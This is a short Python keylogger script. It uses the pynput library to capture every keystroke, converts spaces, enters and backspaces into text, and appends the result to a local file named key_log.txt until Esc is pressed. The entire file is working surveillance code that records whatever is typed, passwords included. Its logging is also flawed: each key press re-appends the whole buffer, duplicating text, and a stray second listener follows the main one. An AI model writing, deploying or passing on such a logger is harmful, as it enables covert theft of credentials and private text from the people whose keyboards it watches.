from pynput.keyboard import Key, Listener

keys_information = "key_log.txt"
keys = []


def on_press(key):
    keys.append(key)
    write_file(keys)


def on_release(key):
    if key == Key.esc:
        return False


def write_file(keys):
    processed_keys = []
    for key in keys:
        key = str(key).replace("'", "")
        if len(processed_keys) != 0 and key == "Key.backspace":
            processed_keys.pop()
        elif key == "Key.space":
            processed_keys.append(" ")
        elif key == "Key.enter":
            processed_keys.append("\n")
        elif key == "Key.esc":
            pass
        else:
            processed_keys.append(key)

    with open(keys_information, 'a') as f:
        for key in processed_keys:
            f.write(key)

def keylog():
    with Listener(on_press=on_press, on_release= on_release) as listener:
        listener.join()

    listener = Listener(on_press=on_press, on_release=on_release)
    listener.start()


if __name__ == "__main__":
    keylog()